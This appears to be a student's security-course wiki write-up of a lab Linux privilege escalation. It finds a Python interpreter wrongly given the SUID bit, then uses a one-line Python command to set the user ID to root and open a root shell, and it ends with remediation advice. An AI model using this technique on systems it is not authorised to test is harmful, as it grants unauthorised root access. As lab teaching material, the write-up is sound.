## [Main Doc](https://github.com/sophialevasseur/SEC-335/wiki/Week-7-%E2%80%90-Linux-Privilege-Escalation)

# Discovery
<img width="599" height="199" alt="image" src="https://github.com/user-attachments/assets/58f00b0e-621b-483e-8cf9-e8ecc2ae10b1" />

```
find / -perm -4000 -type f 2>/dev/null
/usr/bin/sudo
/usr/bin/su
/usr/bin/mount
/opt/lab/bin/python3        ← interpreter should never be SUID

ls -la /opt/lab/bin/python3
-rwsr-xr-x 1 root root 6820416 Mar  5 09:12 /opt/lab/bin/python3
```
<img width="566" height="548" alt="image" src="https://github.com/user-attachments/assets/99fe9e50-d24d-4afc-8cf2-0d733fe9ef26" />


| Command | Output |
| - | - |
| `find / -perm -4000 -type f 2>/dev/null` |  same command as in Phase 0: every regular file with the SUID bit (-perm -4000), errors silenced (2>/dev/null). |
| `/usr/bin/sudo`, `/usr/bin/su`, `/usr/bin/mount` |  tools that are meant to be SUID |
| `/opt/lab/bin/python3` | An interpreter is not on the legitimate SUID list, and it does not live in a standard path |
| ls -la /opt/lab/bin/python3 | confirms the mode string -rwsr-xr-x: the s in the owner's execute slot is the SUID bit. |

* linpeas highlights SUID files outside standard paths; the manual habit is the same check you just ran.

# Exploitation
<img width="605" height="170" alt="image" src="https://github.com/user-attachments/assets/047c7fb1-fce4-4287-956c-5c6e6918cac1" />

## Step 1: Ask Python to promote itself and start a shell.

```
/opt/lab/bin/python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'
id    # uid=0(root)
uid=0(root) gid=0(root) groups=0(root)
```
<img width="771" height="104" alt="image" src="https://github.com/user-attachments/assets/7a250897-ad22-4f69-b366-44360aa0af2b" />

| Command | Output |
| - | - |
| `/opt/lab/bin/python3` | runs the SUID copy of Python. It starts with euid 0 (effective root), because that is what the SUID bit does. |
| `-c` | "run the following text as a Python program" instead of reading a script file. |
| `...` | keep your shell from interpreting the Python code; it is passed through untouched. |
| `import os` |  loads the os module, Python's interface to operating-system functions. |
| `os.setuid(0)` | sets the real user ID to 0. Because euid is already 0, the kernel allows it - and the real uid is promoted to root too, so the whole process is root from here on. |
| `os.system("/bin/bash")` | starts a bash shell inside that now-root process. id inside it prints uid=0(root) |

## Proof
* id prints uid=0(root) immediately - no cron, no waiting. For file evidence run id > /tmp/pwned_7 from the root shell and check it with ls -la /tmp/pwned_7: root-owned.

<img width="605" height="227" alt="image" src="https://github.com/user-attachments/assets/e8064722-3b2c-4ecf-8e2e-2ef352d4153e" />

## Remediation
* Never set SUID on scripting-language interpreters - remove the bit immediately with chmod u-s. General rule: any SUID binary outside /usr/bin, /usr/sbin, /bin, /sbin warrants suspicion and review.


